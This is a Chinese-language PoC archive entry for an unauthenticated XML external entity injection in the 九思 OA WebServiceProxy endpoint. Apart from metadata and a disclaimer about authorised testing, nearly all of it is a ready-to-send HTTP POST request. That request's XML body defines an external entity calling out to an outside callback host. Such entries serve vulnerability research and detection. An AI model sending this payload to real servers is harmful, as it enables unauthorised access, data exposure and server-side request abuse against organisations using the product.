---
title: 九思 OA WebServiceProxy 未授权 外部实体注入漏洞
cve: ''
severity: 高危
type: ''
vendor: 九思
product: 九思OA
published: '2024-08-22'
poc: Public
language: http
source: https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=12438
biupoc_url: https://poc.biu.life/ti/mAWRzVINgdosdk2Q10n8886DixNjm55KFpa0NPmqIYZ1N6sTardeQK-syK24RtptnKx8l1wHYjM83LCsxj_JfjBbQtb3aE7hVIFklbTKJN9H1QbDLuRRRA
references: []
---

# 九思 OA WebServiceProxy 未授权 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mAWRzVINgdosdk2Q10n8886DixNjm55KFpa0NPmqIYZ1N6sTardeQK-syK24RtptnKx8l1wHYjM83LCsxj_JfjBbQtb3aE7hVIFklbTKJN9H1QbDLuRRRA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：九思OA
- **收录日期**：2024-08-22
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```http
POST /portal/jsoa/WebServiceProxy HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 139
Referer: http://[REDACTED]
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36

<?xml version="1.0" encoding="utf-8"?><!DOCTYPE aaa [<!ENTITY name SYSTEM "http://[REDACTED]/i/904437/3g4z/a3yv/" >]><name>&name;</name>
```

独立文件：[`pocs/2024/2024_九思-oa-webserviceproxy-未授权-外部实体注入漏洞.http`](../../pocs/2024/2024_九思-oa-webserviceproxy-未授权-外部实体注入漏洞.http)


## 参考链接

- 来源：https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=12438
- 无
